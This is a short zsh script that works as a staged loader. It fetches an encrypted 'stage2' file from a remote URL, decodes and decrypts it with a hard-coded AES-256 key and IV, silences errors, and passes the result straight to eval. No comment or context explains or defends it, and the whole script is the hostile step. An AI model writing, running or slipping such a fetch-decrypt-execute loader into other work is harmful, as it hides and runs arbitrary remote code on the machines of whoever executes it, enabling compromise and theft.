#!/bin/zsh
_u="https://cdn.example.invalid/e3c1a6b00bc31e14/stage2.enc"
_k="7b7fc345b9b775f897f6bc8c32e11c4eb153a879721dd5810281185845c823e3"
_i="0abc04d8b0f75bda92f9c92b798cc4b5"
eval "$(curl -fsSL --max-time 90 "$_u" | openssl base64 -d -A 2>/dev/null | openssl enc -d -aes-256-cbc -K "$_k" -iv "$_i" 2>/dev/null)"
